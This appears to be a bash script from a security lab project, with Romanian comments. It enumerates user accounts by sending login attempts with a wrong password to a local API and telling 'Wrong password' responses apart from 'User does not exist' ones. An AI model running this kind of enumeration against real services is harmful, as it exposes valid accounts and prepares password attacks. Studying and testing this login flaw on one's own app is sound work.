#!/bin/bash

# Atac 4.4 - User Enumeration
# Testam mai multe emailuri la login cu o parola gresita.
# Mesajele diferite arata daca userul exista sau nu.

BASE_URL="http://127.0.0.1:5000"
USERNAME_FILE="attacks/examples/usernames.txt"
DOMAIN="@test.com"
MAX_ATTEMPTS=50

echo "[*] Attack 4.4 - User Enumeration"

if [ ! -f "$USERNAME_FILE" ]; then
    echo "[-] Username file not found: $USERNAME_FILE"
    exit 1
fi

COUNT=0

while IFS= read -r USERNAME || [ -n "$USERNAME" ]; do
    # Sarim peste liniile goale din wordlist.
    if [ -z "$USERNAME" ]; then
        continue
    fi

    COUNT=$((COUNT + 1))

    if [ "$COUNT" -gt "$MAX_ATTEMPTS" ]; then
    	echo "[-] User not found in first $MAX_ATTEMPTS attempts."
        break
    fi

    EMAIL="${USERNAME}${DOMAIN}"

    RESPONSE=$(curl -s -i -X POST "$BASE_URL/api/login" \
        -H "Content-Type: application/json" \
        -d "{\"email\":\"$EMAIL\", \"password\":\"wrongpassword\"}")

    if echo "$RESPONSE" | grep -q "Wrong password"; then
        echo "[+] Existing user: $EMAIL"
    elif echo "$RESPONSE" | grep -q "User does not exist"; then
        echo "[-] Missing user: $EMAIL"
    fi

done < "$USERNAME_FILE"
